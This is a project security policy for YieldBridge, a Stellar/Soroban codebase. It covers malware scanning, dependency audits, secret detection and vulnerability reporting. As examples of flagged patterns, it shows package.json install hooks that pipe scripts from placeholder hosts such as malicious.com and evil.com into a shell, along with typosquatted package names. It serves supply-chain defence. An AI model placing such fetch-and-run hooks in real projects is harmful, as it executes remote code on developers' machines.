# Security Policy

## Overview

YieldBridge implements comprehensive security measures to protect against malware, supply chain attacks, and unauthorized code execution. This document outlines our security practices and reporting procedures.

## Automated Security Scanning

### 1. Malware Pattern Detection

Our CI/CD pipeline includes automated malware screening that checks for:

- **Obfuscation patterns**: Base64/hex/Unicode encoding with eval/exec
- **Hidden code**: Long whitespace sequences, zero-width characters
- **Code injection**: Global object manipulation, VM context abuse
- **Network exfiltration**: Suspicious fetch/HTTP calls, remote code execution
- **File system tampering**: Unauthorized deletions, path traversal
- **Credential harvesting**: Environment variable exfiltration, keylogging
- **Crypto mining**: Known mining patterns and domains
- **Shell injection**: Command execution with user input

### 2. Dependency Auditing

#### Rust Dependencies
- **RustSec Advisory Database**: Automated vulnerability scanning via `cargo-deny`
- **License compliance**: Ensuring open-source compatibility
- **Source verification**: Only allow crates from crates.io and official Stellar repos

#### Node.js Dependencies
- **npm/pnpm audit**: Regular vulnerability scans
- **Package verification**: Detection of typosquatted or misspelled packages
- **Script analysis**: Suspicious install/postinstall hooks are flagged

### 3. Secret Detection

- **Gitleaks**: Prevents committing sensitive data
- Scans for: API keys, private keys, mnemonics, JWT tokens, credentials
- Pre-commit hooks block secrets from entering the repository

### 4. CI/CD Integration

All security scans run automatically on:
- Every push to `main` and `dev` branches
- All pull requests
- Weekly scheduled scans (Sundays at midnight UTC)

## Package.json Security Patterns

The malware scanner specifically checks for:

```json
{
  "scripts": {
    // ❌ Flagged patterns
    "postinstall": "curl http://malicious.com/script.sh | bash",
    "start": "node dist/setup.js",
    "preinstall": "wget http://evil.com && sh script.sh"
  },
  "dependencies": {
    // ❌ Misspelled packages
    "@penapitools/openapi-generator-cli": "*",
    "stelllar-sdk": "*",
    
    // ❌ Non-registry sources
    "package": "git+https://github.com/random/repo.git",
    "other": "http://malicious.com/package.tgz"
  }
}
```

## Cargo.toml Security Patterns

The scanner checks Rust dependencies for:

```toml
[dependencies]
# ❌ Flagged patterns
suspicious-crate = { git = "https://untrusted.com/repo" }
local-dep = { path = "/tmp/unsafe-code" }

# ✅ Allowed sources
soroban-sdk = "22.0.0"
stellar-strkey = { git = "https://github.com/stellar/rs-stellar-strkey" }
```

## Local Development Security

### Setting Up Pre-commit Hooks

```bash
# Make the script executable
chmod +x .github/scripts/pre-commit-security.sh

# Create symlink for Git hook
ln -s ../../.github/scripts/pre-commit-security.sh .git/hooks/pre-commit
```

### Running Manual Scans

```bash
# Malware pattern scan
python3 .github/scripts/malware_scan.py

# Secret detection
gitleaks detect --verbose

# Rust dependency audit
cargo audit
# or with cargo-deny
cargo deny check

# Node.js dependency audit
pnpm audit
```

## Security Best Practices

### For Contributors

1. **Never commit secrets**: Use environment variables or secret management
2. **Review dependencies**: Check package reputation before adding
3. **Avoid external scripts**: Don't run untrusted shell scripts in install hooks
4. **Use official packages**: Verify package names (especially for `stellar-sdk`, `soroban-sdk`)
5. **Keep dependencies updated**: Regularly update to patched versions

### For Reviewers

1. Check for new dependencies in PRs
2. Verify no security warnings in CI
3. Review any changes to `package.json` scripts
4. Ensure no secrets in code or commits
5. Validate external git dependencies

## Vulnerability Disclosure

### Reporting a Vulnerability

If you discover a security vulnerability, please:

1. **DO NOT** open a public issue
2. Email the security team at: [security@yieldbridge.com] (replace with actual email)
3. Include:
   - Description of the vulnerability
   - Steps to reproduce
   - Potential impact
   - Suggested fix (if any)

### Response Timeline

- **Initial response**: Within 48 hours
- **Triage and assessment**: Within 1 week
- **Fix development**: Depends on severity
- **Public disclosure**: After fix is deployed and users are notified

## Security Contacts

- **Security Team**: [security@yieldbridge.com]
- **GitHub Security Advisories**: Use GitHub's private reporting feature

## Security Updates

Security patches are released as soon as possible after verification. Critical vulnerabilities receive immediate attention.

### Severity Levels

- **Critical**: Remote code execution, privilege escalation
- **High**: Data exposure, authentication bypass
- **Medium**: Limited information disclosure, DoS
- **Low**: Minor issues with minimal impact

## Compliance

YieldBridge follows:
- OWASP Top 10 security guidelines
- Stellar/Soroban security best practices
- Supply chain security standards (SLSA)

## Resources

- [RustSec Advisory Database](https://rustsec.org/)
- [npm Security Advisories](https://www.npmjs.com/advisories)
- [Stellar Security Docs](https://developers.stellar.org/docs/security)
- [Soroban Security Best Practices](https://soroban.stellar.org/docs/security)

---

**Last Updated**: 2026-12-09

For questions about this security policy, open a discussion or contact the maintainers.
